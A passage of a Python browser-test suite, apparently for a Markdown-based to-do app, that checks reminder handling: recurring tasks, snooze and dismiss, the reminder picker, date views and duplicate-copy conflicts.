    check("…Undo brings them back", r3_line(fg, "one.md", "remind") == f"[2026-12-27, {REL}]" and r3_line(fg, "one.md", "status") == "open", fg.files()["one.md"])
    page.evaluate("async () => { await __todo.toggleDone(__todo.get('t-one')); }"); page.wait_for_timeout(400)
    page.evaluate("async () => { await __todo.toggleDone(__todo.get('t-one')); }"); page.wait_for_timeout(400)
    check("…unchecking a done task later doesn't", r3_line(fg, "one.md", "status") == "open" and r3_line(fg, "one.md", "remind") == "", fg.files()["one.md"])
    check("rules: never wrote without If-Match, no page errors", not fg.violations and not errors, (fg.violations[:2], errors[:3]))
    ctx.close()

    # --- repeating: Recycle and Copy, subtasks with and without their own due date ---
    def fam(rep):
        return {"rent.md": F("t-rent", "Rent", f"due: 2026-12-25\nremind: [2026-12-25 08:00, 2026-12-25 09:00 due+0@09:00]\nremind_text: Pay\nrepeat: {rep}\n"),
                "check.md": F("t-check", "Write the check", "parent: t-rent\n".replace("parent: t-rent\n", "") + "due: 2026-12-23\nremind: [2026-12-22 17:00 due-1@17:00, 2026-12-26 10:00]\n").replace("order: 1\n", "parent: t-rent\norder: 1\n"),
                "env.md": F("t-env", "Envelope", "remind: 2026-12-26 11:00\n").replace("order: 1\n", "parent: t-rent\norder: 2\n")}
    ctx, page, errors, fg = r3_open(browser, fam("weekly"))
    page.evaluate("() => __todo.toggleDone(__todo.get('t-rent'))"); page.wait_for_timeout(600)
    f = {n: (r3_line(fg, n, "due"), r3_line(fg, n, "remind")) for n in ("rent.md", "check.md", "env.md")}
    check("Recycle: the fixed reminder goes, the relative one is rebuilt", f["rent.md"] == ("2027-01-01", "2027-01-01 09:00 due+0@09:00") and r3_line(fg, "rent.md", "remind_text") == "Pay", f)
    check("…a subtask's own due date moves by the same 7 days, its relative reminder follows, its fixed one goes", f["check.md"] == ("2026-12-30", "2026-12-29 17:00 due-1@17:00"), f)
    check("…a subtask without a due date: its fixed reminder goes", f["env.md"] == ("", ""), f)
    r3_undo(page)
    check("…Undo restores it all", {n: fg.files()[n] for n in fam("weekly")} == {**fam("weekly")}, {n: fg.files()[n] for n in fam("weekly")})
    check("Recycle: no page errors, no violations", not errors and not fg.violations, (errors[:3], fg.violations[:2]))
    ctx.close()
    ctx, page, errors, fg = r3_open(browser, fam("weekly, keep copies"))
    page.evaluate("() => { __todo.toggleDone(__todo.get('t-rent')); }"); page.wait_for_selector("#modal [data-a=one]"); page.click("#modal [data-a=one]"); page.wait_for_timeout(900)
    names = sorted(n for n in fg.files() if n.endswith(".md"))
    new = {re.sub(r"-\d{8}.*", "", n): n for n in names if re.search(r"-\d{8}", n)}
    check("Copy: the completed original keeps no reminders (remind_text stays)", r3_line(fg, "rent.md", "status") == "done" and r3_line(fg, "rent.md", "remind") == "" and r3_line(fg, "rent.md", "remind_text") == "Pay", fg.files()["rent.md"])
    g = {k: (r3_line(fg, n, "due"), r3_line(fg, n, "remind")) for k, n in new.items()}
    check("…the copy gets the relative one, rebuilt; the fixed one isn't copied; the subtask copies the same", g.get("rent") == ("2027-01-01", "2027-01-01 09:00 due+0@09:00")
          and g.get("write-the-check") == ("2026-12-30", "2026-12-29 17:00 due-1@17:00") and g.get("envelope") == ("", ""), g)
    r3_undo(page); page.wait_for_timeout(400)
    check("…Undo: the copies go and the original is back", sorted(n for n in fg.files() if n.endswith(".md")) == ["check.md", "env.md", "rent.md"] and fg.files()["rent.md"] == fam("weekly, keep copies")["rent.md"], (sorted(fg.files()), fg.files()["rent.md"]))
    check("Copy: no page errors, no violations", not errors and not fg.violations, (errors[:3], fg.violations[:2]))
    ctx.close()

    # --- the daily routine: dismissed on day 1, rings again on day 2; a repeat without a due date is inactive ---
    ctx, page, errors, fg = r3_open(browser, {"pills.md": F("t-pills", "Pills", "due: 2026-12-25\nremind: 2026-12-25 09:30 due+0@09:30\nrepeat: daily\n"),
                                              "idle.md": F("t-idle", "Idle", "remind: 2026-12-26 08:00\nrepeat: daily\n", order=2),
                                              "two.md": F("t-two", "Two at once", "due: 2026-12-25\nremind: [2026-12-25 09:45, 2026-12-25 09:45 silent due+0@09:45]\n", order=3)})
    page.evaluate("() => __todo.remindTick()"); page.wait_for_selector("#modal .rmd-pop-text", timeout=4000)
    check("a repeating task's reminder pops up", page.inner_text("#modal .rmd-pop-text") == "Pills")
    page.click("#modal [data-a=dismiss]"); page.wait_for_timeout(600)
    check("Dismiss on a repeating task is written to the file: the date and the rule stay", r3_line(fg, "pills.md", "remind") == "2026-12-25 due+0@09:30", fg.files()["pills.md"])
    page.wait_for_selector("#modal .rmd-pop-text", timeout=4000)
    check("two reminders at the same minute are one popup", page.inner_text("#modal .rmd-pop-text") == "Two at once")
    page.click("#modal [data-a='s:10m']"); page.wait_for_timeout(600)
    check("…and Snooze moves both, keeping their kinds (the same time as each other)", re.fullmatch(r"\[(2026-12-25 10:1\d), \1 silent due\+0@09:45\]", r3_line(fg, "two.md", "remind")) is not None, r3_line(fg, "two.md", "remind"))
    page.evaluate("() => __todo.toggleDone(__todo.get('t-pills'))"); page.wait_for_timeout(500)
    check("checked off: rebuilt for the next day, with its time", r3_line(fg, "pills.md", "remind") == "2026-12-26 09:30 due+0@09:30", fg.files()["pills.md"])
    page.evaluate("() => __shift(24 * 3600000)"); page.evaluate("() => __todo.remindTick()"); page.wait_for_timeout(500)
    seen = []
    for _ in range(4):
        if not page.locator("#modal .rmd-pop-text").count(): break
        seen.append(page.inner_text("#modal .rmd-pop-text")); page.click("#modal .rmd-pop-x"); page.wait_for_timeout(300)
    check("…and it rings again on day 2", "Pills" in seen, seen)
    page.evaluate("() => __todo.toggleDone(__todo.get('t-idle'))"); page.wait_for_timeout(500)
    check("repeat: without a due date is inactive: it checks off like a normal task and keeps the phrase", r3_line(fg, "idle.md", "status") == "done" and r3_line(fg, "idle.md", "repeat") == "daily" and r3_line(fg, "idle.md", "due") == "", fg.files()["idle.md"])
    check("daily routine: no page errors, no violations", not errors and not fg.violations, (errors[:3], fg.violations[:2]))
    ctx.close()

    # --- tools/check_tasks.py knows the grammar ---
    with tempfile.TemporaryDirectory() as d:
        d = pathlib.Path(d); (d / "README.md").write_bytes((ROOT / "docs" / "task-folder-README.md").read_bytes())
        put = lambda n, i, extra: (d / n).write_text(F(f"t-20261225-{i}", n, extra), encoding="utf-8", newline="\n")
        cfg = lambda n: (d / "_todo.json").write_text(json.dumps({"format": n, "folders": []}), encoding="utf-8")
        put("ok.md", "aaa1", "due: 2030-12-31\nremind: [2030-12-27, 2030-12-28 17:00 silent, 2030-12-29 12:00 due-2@12:00, 2030-12-31 due+0@08:00]\n"); cfg(6)
        run = lambda: subprocess.run([sys.executable, str(ROOT / "tools" / "check_tasks.py"), "--folder", str(d)], capture_output=True, text=True, encoding="utf-8")
        r = run(); check("check_tasks.py: every kind of reminder is fine in a format-6 folder", r.returncode == 0, r.stdout + r.stderr)
        cfg(5); r = run(); check("…in a format-5 folder: WARN", r.returncode == 1 and "still says format 5" in r.stdout, r.stdout)
        cfg(6)
        put("stale.md", "aaa2", "due: 2030-12-31\nremind: 2030-12-20 12:00 due-2@12:00\n"); put("nodue.md", "aaa3", "remind: 2030-12-20 12:00 due-2@12:00\n")
        put("snz.md", "aaa4", "due: 2030-12-31\nremind: 2030-12-29 12:10 due-2@12:00\n"); put("bad.md", "aaa5", "remind: 2030-12-20 25:00\n")
        out = run().stdout
        part = lambda n: out.split(n + "\n", 1)[-1].split("\n\n")[0].split(".md\n")[0]
        check("…a relative one earlier than its rule: WARN; without a due date: WARN; snoozed: info; not the grammar: ERROR",
              "WARN" in part("stale.md") and "WARN" in part("nodue.md") and "info" in part("snz.md") and "WARN" not in part("snz.md") and "ERROR" in part("bad.md"), out)


def test_r3_days(browser):
    """R3-2: the daily routine over four days, in both repeat modes, with a subtask: snooze, ring again, dismiss, Done, Undo, Done."""
    print("\n[days] the daily routine over several days")
    ctx, page, errors, fg = r3_open(browser, {"a.md": r3_fm("t-a", "A")}); fx = ROOT / "tests" / "fixtures" / "frontmatter"
    odd = "\ufeff---\r\nstatus: open   # mine\r\nweird: \"kept\"\r\ntitle: 'Quoted: title'\r\nid: t-odd\r\nremind: [\"2026-12-28 17:00\", junk]\r\ndue: 2026-12-30\r\ntags_x: [a,  b]\r\n---\r\nLine 1\nLine 2\r\n"
    texts = {f.name: f.read_bytes().decode("utf-8") for f in sorted(fx.glob("*.md"))} | {"odd": odd}
    r = page.evaluate("""texts => { const T = __todo, bad = []; let n = 0;
      for (const [name, text] of Object.entries(texts)){ const mk = () => T.parseTask('x.md', text, 'v1'), t = mk(); if (t.readonly || t.noId) continue; n++;
        if (T.taskText(t) !== text) bad.push([name, 'unchanged', T.taskText(t)]);
        const want = T.donePatch(text, '2026-12-25'), d = mk(); d.status = 'done'; d.completed = d.completed || '2026-12-25'; d.remind = T.remindDone(d.remind);
        if (want != null && T.taskText(d) !== want) bad.push([name, 'done', T.taskText(d), want]);
        const lines = x => x.split(/(?<=\\n)/), o = mk(); o.order = 7.5; const ol = lines(text), nl = lines(T.taskText(o)).filter(l => !/^order: 7\\.5\\r?\\n$/.test(l));
        if (!T.taskText(o).includes('order: 7.5') || nl.join('') !== ol.filter(l => !/^order:/.test(l)).join('')) bad.push([name, 'order', T.taskText(o)]);
        const b = mk(); b.body = 'New\\nbody\\n'; const bt = T.taskText(b); if (T.parseTask('x.md', bt, '').body !== b.body || !text.startsWith(bt.slice(0, bt.indexOf('New')).trimEnd())) bad.push([name, 'body', bt]); }
      return [n, bad]; }""", texts)
    check("saving changes only the lines it needs (every fixture: nothing, Done = HTA Alarms' bytes, order, body)", r[0] >= 12 and not r[1], (r[0], r[1][:3])); ctx.close()
    for mode, rep in (("Recycle", "daily"), ("Copy", "daily, keep copies")):
        files = {"pills.md": r3_fm("t-pills", "Pills", "due: 2026-12-25\nremind: [2026-12-25 09:30 due+0@09:30, 2026-12-25 09:35 silent]\nodd: \"kept\"\nrepeat: %s\n" % rep),
                 "water.md": r3_fm("t-water", "Water", "parent: t-pills\ndue: 2026-12-25\nremind: 2026-12-25 09:40 due+0@09:40\n", order=2)}
        ctx, page, errors, fg = r3_open(browser, files)
        mds = lambda: {n: t for n, t in fg.files().items() if n.endswith(".md") and not n.startswith(".trash")}
        cur = lambda title: next((n for n, t in mds().items() if f"title: {title}\n" in t and "status: open" in t), None)
        text = lambda: page.inner_text("#modal .rmd-pop-text") if page.locator("#modal .rmd-pop-text").count() else ""

        def ring(answers):
            """Answer every popup that is due now ({text: button}). → what popped up"""
            seen = []
            for _ in range(6):
                page.evaluate("() => __todo.remindTick()"); page.wait_for_timeout(350); t = text()
                if not t: break
                seen.append(t); page.click(f"#modal [data-a='{answers.get(t, 'dismiss')}']"); page.wait_for_timeout(450)
            return sorted(seen)

        def done():
            page.evaluate("id => { __todo.toggleDone(__todo.get(id)); }", r3_line(fg, cur("Pills"), "id")); page.wait_for_timeout(500)
            if page.locator("#modal [data-a=all]").count():
                page.click("#modal [data-a=all]"); page.wait_for_timeout(300)
                if page.locator("#modal [data-a=all]").count(): page.click("#modal [data-a=all]")      # "Check all" asks for a second tap
            page.wait_for_timeout(700)

        for day in (25, 26, 27, 28):
            d, n = f"2026-12-{day}", f"2026-12-{day + 1}"
            first = ring({"Pills": "s:10m"})
            check(f"{mode}, Dec {day}: both ring{' (the two due together at once)' if day == 25 else ''}", set(first) == {"Pills", "Water"}, (first, mds()))
            page.evaluate("() => __shift(11 * 60000)"); again = ring({})
            check(f"{mode}, Dec {day}: snoozed rings again, dismissed doesn't", again and set(again) == {"Pills"}, again)
            page.evaluate("() => __shift(60 * 60000)"); quiet = ring({}); before = mds()
            check(f"{mode}, Dec {day}: after Dismiss it stays quiet; the dates and rules are still in the files", quiet == [] and f"{d} due+0@09:30" in r3_line(fg, cur("Pills"), "remind") and r3_line(fg, cur("Water"), "remind") == f"{d} due+0@09:40", (quiet, before))
            done(); after = mds(); r3_undo(page); page.wait_for_timeout(700)
            check(f"{mode}, Dec {day}: Done, then Undo: the same bytes, no file more or less", mds() == before and after != before, (before, mds()))
            done(); p, w = cur("Pills"), cur("Water")
            check(f"{mode}, Dec {day}: Done moves both to the next day, with their times; the fixed reminder goes",
                  bool(p and w) and [r3_line(fg, p, "due"), r3_line(fg, p, "remind"), r3_line(fg, w, "due"), r3_line(fg, w, "remind")] == [n, f"{n} 09:30 due+0@09:30", n, f"{n} 09:40 due+0@09:40"]
                  and r3_line(fg, w, "parent") == r3_line(fg, p, "id") and ('odd: "kept"' if mode == "Recycle" else "odd: kept") in fg.files()[p] and 'odd: "kept"' in fg.files()["pills.md"], mds())
            check(f"{mode}, Dec {day}: exactly one open Pills and one open Water", sum("status: open" in t for t in mds().values()) == 2 and len(mds()) == (2 if mode == "Recycle" else 2 * (day - 23)), sorted(mds()))
            page.evaluate("() => { __shift((24 * 60 - 71) * 60000); __todo.newDayCheck(); }"); page.wait_for_timeout(300)
        check(f"{mode}: no page errors, If-Match on every write", not errors and not fg.violations, (errors[:3], fg.violations[:2])); ctx.close()


def test_r33_picker(browser):
    print("\n[29] R3-3: setting reminders in the editor (date only, spoken, silent, relative)")
    F = r3_fm
    KEEP = "[2026-12-30 08:00, 2026-12-27, 2026-12-29 12:10 due-2@12:00, 2026-12-28 due-3@07:00]"      # unsorted on purpose, one snoozed, one dismissed
    files = {"a.md": F("t-a", "Alpha", f"due: 2026-12-31\nremind: {KEEP}\nflavor: mint\n"), "b.md": F("t-b", "Beta", "due: 2027-01-10\n", order=2),
             "c.md": F("t-c", "Gamma", order=3), "d.md": F("t-d", "Delta", "due: 2027-01-08\nrepeat: weekly\n", order=4)}
    vals = lambda page: page.eval_on_selector_all("#rmd-list .rmd-in", "els => els.map(e => e.dataset.v)")
    words = lambda page: page.eval_on_selector_all("#rmd-list .rmd-in", "els => els.map(e => e.textContent)")
    P = lambda page, k: page.click(f"#rpk [data-p='{k}']")
    for phone in (True, False):
        w = "phone" if phone else "PC"
        ctx, page, errors, fg = r3_open(browser, files, phone=phone)
        def opn(i): page.evaluate("i => { __todo.closeDrawer(true); __todo.openDrawer(i); }", i); page.wait_for_selector("#drawer.open")
        opn("t-a")
        check(f"{w}: each reminder says its kind in words", words(page) == ["Wed, Dec 30, 8:00 AM", "Sun, Dec 27", "Tue, Dec 29, 12:10 PM · 2 days before due at 12:00 PM", "Mon, Dec 28 · 3 days before due at 7:00 AM"], words(page))
        for i in range(4):
            page.locator("#rmd-list .rmd-in").nth(i).click(); page.wait_for_selector("#rpk-bg.on"); P(page, "next"); P(page, "cancel")
        check(f"{w}: Cancel changes nothing (also from the time step)", page.is_disabled("#d-save"))
        for i in (0, 2):
            page.locator("#rmd-list .rmd-in").nth(i).click(); page.wait_for_selector("#rpk-bg.on"); P(page, "next"); P(page, "back"); P(page, "next"); P(page, "ok")
        check(f"{w}: OK without a change keeps the value, a snoozed one too", page.is_disabled("#d-save"), vals(page))
        opn("t-a"); page.fill("#f-title", "Alpha 2"); page.evaluate("() => __todo.saveDrawer()"); page.wait_for_timeout(400)
        check(f"{w}: untouched reminders are written back byte for byte", f"\nremind: {KEEP}\n" in fg.files()["a.md"] and "title: Alpha 2" in fg.files()["a.md"], fg.files()["a.md"])
        # every kind, on a task with a due date
        opn("t-b")
        page.click("[data-rq=add]"); page.wait_for_selector("#rpk-bg.on")
        check(f"{w}: a new reminder starts as “On a date”, with No time and Set a time", page.get_attribute("#rpk [data-p='on:date']", "aria-pressed") == "true" and page.is_visible("#rpk [data-p=notime]") and page.is_enabled("#rpk [data-p='on:rel']"))
        P(page, "d:2026-12-28"); P(page, "notime")
        check(f"{w}: No time → a date only", vals(page) == ["2026-12-28"] and words(page) == ["Mon, Dec 28"], vals(page))
        page.click("[data-rq=add]"); P(page, "d:2026-12-29"); P(page, "next")
        check(f"{w}: the sound is Spoken by default", page.get_attribute("#rpk [data-p='snd:on']", "aria-pressed") == "true")
        P(page, "h:5"); P(page, "mi:0"); P(page, "ap:PM"); P(page, "snd:off"); page.screenshot(path=str(SHOTS / f"50-{w.lower()}-reminder-time-silent.png")); P(page, "ok")
        check(f"{w}: a silent one", vals(page)[1] == "2026-12-29 17:00 silent" and words(page)[1] == "Tue, Dec 29, 5:00 PM · silent", vals(page))
        page.click("[data-rq=add]"); P(page, "on:rel")
        check(f"{w}: relative starts at “on the due date”", "on the due date" in page.inner_text("#rpk-relwords"))
        page.fill("#rpk-n", "14"); page.screenshot(path=str(SHOTS / f"51-{w.lower()}-reminder-relative.png"))
        check(f"{w}: typing a number means days before", page.inner_text("#rpk-relwords") == "14 days before due" and "Dec 27" in page.inner_text("#rpk .rpk-big"), page.inner_text("#rpk"))
        P(page, "n+1"); P(page, "side:+"); P(page, "side:-"); P(page, "next"); P(page, "h:12"); P(page, "mi:30"); P(page, "ap:PM"); P(page, "ok")
        check(f"{w}: relative with a time", vals(page)[2] == "2026-12-28 12:30 due-13@12:30" and words(page)[2] == "Mon, Dec 28, 12:30 PM · 13 days before due", vals(page))
        page.click("[data-rq=add]"); P(page, "on:rel"); P(page, "side:+"); P(page, "n+1"); P(page, "notime")
        check(f"{w}: relative without a time, after the due date", vals(page)[3] == "2027-01-12 due+2", vals(page))
        page.click("[data-rq=due]")
        check(f"{w}: the quick pick “On the due date” is relative", vals(page)[4] == "2027-01-10 09:00 due+0@09:00", vals(page))
        # change a kind: relative → a date; silent → spoken; remove one
        page.locator("#rmd-list .rmd-in").nth(3).click(); page.wait_for_selector("#rpk-bg.on"); P(page, "on:date"); P(page, "notime")
        page.locator("#rmd-list .rmd-in").nth(1).click(); page.wait_for_selector("#rpk-bg.on"); P(page, "next"); P(page, "snd:on"); P(page, "ok")
        check(f"{w}: changing a kind: relative → fixed, silent → spoken", vals(page)[3] == "2027-01-12" and vals(page)[1] == "2026-12-29 17:00", vals(page))
        page.locator("#rmd-list .rmd-x").nth(0).click()
        page.evaluate("() => __todo.saveDrawer()"); page.wait_for_timeout(500)
        check(f"{w}: saved as one sorted list", r3_line(fg, "b.md", "remind") == "[2026-12-28 12:30 due-13@12:30, 2026-12-29 17:00, 2027-01-10 09:00 due+0@09:00, 2027-01-12]", fg.files()["b.md"])
        opn("t-c"); page.click("[data-rq=add]"); page.wait_for_selector("#rpk-bg.on")
        check(f"{w}: without a due date “Relative to due” is greyed out, and says why", page.is_disabled("#rpk [data-p='on:rel']") and "needs a due date" in page.inner_text("#rpk"))
        P(page, "cancel")
        opn("t-d"); page.click("[data-rq=add]"); page.wait_for_selector("#rpk-bg.on")
        check(f"{w}: on a repeating task a new reminder is relative by default, on the due date", page.get_attribute("#rpk [data-p='on:rel']", "aria-pressed") == "true" and "on the due date" in page.inner_text("#rpk-relwords"))
        P(page, "next"); P(page, "ok")
        check(f"{w}: …saved with its rule", vals(page) == ["2027-01-08 09:00 due+0@09:00"], vals(page))
        if not phone:                                   # the keyboard alone
            opn("t-c"); page.focus("[data-rq=add]"); page.keyboard.press("Enter"); page.wait_for_selector("#rpk-bg.on")
            def tab_to(k):
                for _ in range(60):
                    if page.evaluate("() => document.activeElement?.dataset?.p || ''") == k: return True
                    page.keyboard.press("Tab")
                return False
            ok = tab_to("d:2026-12-30") and (page.keyboard.press("Enter") or True) and page.evaluate("() => document.activeElement.dataset.p") == "d:2026-12-30"
            ok = ok and tab_to("next") and (page.keyboard.press("Enter") or True) and tab_to("snd:off") and (page.keyboard.press("Space") or True) and tab_to("ok") and (page.keyboard.press("Enter") or True)
            check("PC: the keyboard alone sets a silent reminder (the focus stays in the picker and survives each step)", ok and vals(page) and vals(page)[0].startswith("2026-12-30 ") and vals(page)[0].endswith(" silent"), vals(page))
            page.focus("[data-rq=add]"); page.keyboard.press("Enter"); page.wait_for_selector("#rpk-bg.on"); page.keyboard.press("Escape")
            check("PC: Esc cancels", page.is_hidden("#rpk-bg") and len(vals(page)) == 1)
        page.evaluate("() => __todo.closeDrawer(true)")
        check(f"{w}: no page errors, no violations", not errors and not fg.violations, (errors[:3], fg.violations[:2]))
        ctx.close()



R34_TABLE = [  # remind, due, on the phone (kind, date, colour class, red !), section — the spec's table, today = Dec 25
    ("[2026-12-20, 2026-12-23]", "", ("remind", "12/23", "due-over", False), "Overdue"),
    ("[2026-12-23, 2026-12-28]", "", ("remind", "12/23", "due-over", False), "Overdue"),
    ("[2026-12-23, 2026-12-25, 2026-12-28]", "", ("remind", "12/25", "due-today", False), "Today"),
    ("[2026-12-28, 2027-01-02]", "", ("remind", "12/28", "due-later", False), "Upcoming"),
    ("2026-12-28", "2027-01-05", ("remind", "12/28", "due-later", False), "Upcoming"),
    ("2026-12-28", "2026-12-26", ("due", "12/26", "due-later", False), "Upcoming"),
    ("2026-12-23", "2026-12-25", ("due", "12/25", "due-today", True), "Today"),
    ("2026-12-28", "2026-12-25", ("due", "12/25", "due-today", True), "Today"),
    ("2026-12-25", "2026-12-23", ("due", "12/23", "due-over", False), "Overdue"),
    ("2026-12-20", "2026-12-23", ("due", "12/23", "due-over", False), "Overdue"),
    ("2026-12-28", "2026-12-28", ("due", "12/28", "due-later", False), "Upcoming"),      # a tie: the due date
    ("2026-12-25 08:00", "", ("remind", "12/25", "due-today", False), "Today"),          # its time has passed: still today
]


def test_r34_dates(browser):
    print("\n[34] R3-4: the main date, both dates on the PC, the date popup, conflict copies once, midnight")
    dates = """id => [...document.querySelectorAll(`.row[data-id="${id}"] .row-date`)].map(b => [b.dataset.k, b.querySelector('.row-md')?.textContent || b.textContent.trim(),
        [...b.classList].find(c => c.startsWith('due-')), !!b.querySelector('.row-duenow')])"""
    section = """id => { let el = document.querySelector(`.row[data-id="${id}"]`); while (el && !el.classList.contains('group-head')) el = el.previousElementSibling; return el ? el.textContent.replace(/[▾▸]/, '').trim() : null; }"""
    ids = "() => [...document.querySelectorAll('#rows .row[data-id]')].map(r => r.dataset.id)"
    files = {f"t{n}.md": r3_fm(f"t-{n}", f"Row {n}", (f"due: {d}\n" if d else "") + f"remind: {r}\n", order=n) for n, (r, d, _, _) in enumerate(R34_TABLE)}
    files["none.md"] = r3_fm("t-none", "Undated", order=50)
    for phone in (True, False):
        who = "phone" if phone else "PC"
        ctx, page, errors, fg = r3_open(browser, files, phone=phone, view="due")
        page.evaluate("() => { __todo.TODAY_OPEN.up = __todo.TODAY_OPEN.later = __todo.TODAY_OPEN.over = true; __todo.render(); }")
        for n, (r, d, shown, sec) in enumerate(R34_TABLE):
            got, where = page.evaluate(dates, f"t-{n}"), page.evaluate(section, f"t-{n}") or ""
            ok = (len(got) == 1 and tuple(got[0]) == shown) if phone else (len(got) == (2 if d else 1) and list(shown) in got and (not d or [g[0] for g in got] == ["remind", "due"]))
            check(f"{who}: remind {r}, due {d or '–'} → {shown[1]} under {sec}", ok and where.lower().startswith(("upcoming", "later") if sec == "Upcoming" else sec.lower()), (got, where))
        got = page.evaluate(ids)
        check(f"{who}: every dated task once, the undated one not", sorted(got) == sorted(f"t-{n}" for n in range(len(R34_TABLE))), got)
        check(f"{who}: the overdue badge counts them all", page.evaluate("__todo.overdueCount()") == 4)
        check(f"{who}: the day backgrounds follow the main date", page.evaluate("""() => { const bg = i => getComputedStyle(document.querySelector(`.row[data-id="t-${i}"]`)).backgroundColor; return bg(2) === bg(6) && bg(3) === bg(4); }"""))
        page.screenshot(path=str(SHOTS / f"51-{'phone' if phone else 'pc'}-r34-today.png"))
        page.evaluate("() => { __todo.S.view = 'list'; localStorage.setItem('todo.sort|folder:', JSON.stringify('date')); __todo.render(); }")
        page.locator('.lv-sw button', has_text="Date").click(); page.wait_for_timeout(150)
        order = page.evaluate(ids)
        md = [page.evaluate("id => __todo.mainDate(__todo.get(id), '2026-12-25').d", i) for i in order]
        check(f"{who}: Date sort = main date, the undated one last", md[:-1] == sorted(md[:-1]) and order[-1] == "t-none", list(zip(order, md)))
        check(f"{who}: opening and drawing wrote nothing", all(fg.files()[k] == v for k, v in files.items()))
        page.screenshot(path=str(SHOTS / f"52-{'phone' if phone else 'pc'}-r34-list.png"))
        check(f"{who}: no page errors", not errors, errors[:3]); ctx.close()

    # --- the popup, arrows, undated rows (PC) ---
    F = {"rel.md": r3_fm("t-rel", "Relative", "due: 2027-01-05\nremind: [2026-12-27 09:00, 2027-01-03 12:00 due-2@12:00]\n"),
         "un.md": r3_fm("t-un", "Undated", order=2), "past.md": r3_fm("t-past", "Old ones", "remind: [2026-12-20, 2026-12-23, 2026-12-28]\n", order=3),
         "same.md": r3_fm("t-same", "Two that day", "remind: [2026-12-27 09:00, 2026-12-27 17:00 silent]\n", order=4)}
    ctx, page, errors, fg = r3_open(browser, F)
    dbtn = lambda i, k: page.locator(f'.row[data-id="{i}"] .row-date[data-k={k}]')
    dbtn("t-rel", "remind").click(); page.wait_for_selector("#modal .dp-list")
    items = page.locator("#modal .dp-date").all_inner_texts()
    check("the popup lists all the task's dates; the tapped one is picked", len(items) == 4 and "Dec 27" in items[0] and "2 days before due" in items[1] and "Jan 5" in items[3] and page.locator("#modal .dp-on").inner_text() == items[0], items)
    page.screenshot(path=str(SHOTS / "53-pc-r34-date-popup.png"))
    page.locator("#modal .dp-date").nth(1).click(); check("a relative one says it moves for this occurrence only", "this occurrence only" in page.inner_text("#modal"))
    date_choice(page, "1 day later"); page.wait_for_timeout(500)
    check("…its date moves, time and rule stay", r3_line(fg, "rel.md", "remind") == "[2026-12-27 09:00, 2027-01-04 12:00 due-2@12:00]", fg.files()["rel.md"])
    check("the Undo message names the date", "Remind date → Jan 4" in page.inner_text("#undo-msg"), page.inner_text("#undo-msg"))
    r3_undo(page); check("…Undo: the same bytes", fg.files()["rel.md"] == F["rel.md"], fg.files()["rel.md"])
    dbtn("t-rel", "due").click(); check("tapping the due date picks it", "Due" in page.locator("#modal .dp-on").inner_text())
    date_choice(page, "1 day later"); page.wait_for_timeout(500)
    check("…due moves and the relative one follows, the fixed one stays", r3_line(fg, "rel.md", "due") == "2027-01-06" and r3_line(fg, "rel.md", "remind") == "[2026-12-27 09:00, 2027-01-04 12:00 due-2@12:00]" and "Due date → Jan 6" in page.inner_text("#undo-msg"), fg.files()["rel.md"])
    r3_undo(page)
    dbtn("t-un", "remind").click(); date_choice(page, "Tomorrow"); page.wait_for_timeout(500)
    check("an undated row's date sets a remind date, not a due date", r3_line(fg, "un.md", "remind") == "2026-12-26" and r3_line(fg, "un.md", "due") == "", fg.files()["un.md"])
    r3_undo(page); check("…Undo removes the line again", fg.files()["un.md"] == F["un.md"])
    page.evaluate("async () => { const t = __todo.get('t-past'); t.title = 'Old ones, renamed'; await __todo.saveTask(t); }"); page.wait_for_timeout(200)
    check("any save tidies the older remind dates", r3_line(fg, "past.md", "remind") == "[2026-12-23, 2026-12-28]", fg.files()["past.md"])
    arr = page.locator('.row[data-id="t-same"]')
    arr.locator("[data-act=q-up]").click(); arr.locator("[data-act=q-up]").click(); page.wait_for_timeout(1300)
    check("PC arrows move the main date: every reminder that day, times kept", r3_line(fg, "same.md", "remind") == "[2026-12-29 09:00, 2026-12-29 17:00 silent]", fg.files()["same.md"])
    r3_undo(page); arr.locator("[data-act=q-dot]").click(); page.wait_for_timeout(500)
    check("● moves it to today; a time already past becomes a date only", r3_line(fg, "same.md", "remind") == "[2026-12-25, 2026-12-25 17:00 silent]", fg.files()["same.md"])
    r3_undo(page)
    b = dbtn("t-rel", "due").bounding_box(); x, y = b["x"] + b["width"] / 2, b["y"] + b["height"] / 2
    page.mouse.move(x, y); page.mouse.down(); page.mouse.move(x, y - 40, steps=4); bub = page.inner_text("#lv-bubble"); page.mouse.up(); page.wait_for_timeout(500)
    check("dragging a date moves the date touched", bub.startswith("Due") and r3_line(fg, "rel.md", "due") == "2027-01-06", (bub, fg.files()["rel.md"]))
    check("no page errors", not errors, errors[:3]); check("If-Match on every write", not fg.violations, fg.violations[:2]); ctx.close()

    # --- two files, one id ---
    G = {"gate.md": r3_fm("t-g", "Fix gate", "due: 2026-12-25\nremind: [2026-12-23, 2026-12-28]\n", "Mine\n"),
         "gate-HOMEPC.md": r3_fm("t-g", "Fix gate latch", "due: 2026-12-27\n", "Theirs\n"), "sub.md": r3_fm("t-sub", "A subtask", "parent: t-g\n"),
         "other.md": r3_fm("t-o", "Other", "remind: 2026-12-25\n", order=2)}
    for phone in (True, False):
        ctx, page, errors, fg = r3_open(browser, G, phone=phone); who = "phone" if phone else "PC"
        page.evaluate("() => { __todo.S.expanded.add('t-g'); __todo.TODAY_OPEN.up = __todo.TODAY_OPEN.later = __todo.TODAY_OPEN.over = true; __todo.render(); }")
        seen = {}
        for name, js in {"folder": "S.view = 'list'", "today": "S.view = 'due'", "search": "S.q = 'latch'", "search 2": "S.q = 'gate'", "filter": "S.q = ''"}.items():
            page.evaluate(f"() => {{ __todo.{js}; __todo.render(); }}"); seen[name] = page.evaluate(ids)
        check(f"{who}: no id twice in any view, search included; a search for the hidden copy finds the row", all(len(v) == len(set(v)) and not any("~" in i for i in v) and "t-g" in v for v in seen.values()), seen)
        page.evaluate("() => { __todo.S.view = 'list'; __todo.render(); }")
        dup = page.locator('.row[data-id="t-g"] .row-dup')
        check(f"{who}: one row with ⚠ 2 copies; nothing written", dup.count() == 1 and "2 copies" in dup.inner_text() and fg.files()["gate.md"] == G["gate.md"], page.inner_text("#rows"))
        dup.click(); page.wait_for_selector("#modal .cf-diff"); txt = page.inner_text("#modal")
        page.screenshot(path=str(SHOTS / f"54-{'phone' if phone else 'pc'}-r34-copies.png"))
        check(f"{who}: tapping it compares the two", "gate.md" in txt and "gate-HOMEPC.md" in txt and "Fix gate latch" in txt and "Fix gate" in txt, txt)
        page.click("#modal [data-a=b]" if phone else "#modal [data-a=a]"); page.wait_for_timeout(700)
        keep, lose = ("gate-HOMEPC.md", "gate.md") if phone else ("gate.md", "gate-HOMEPC.md")
        fs = fg.files()
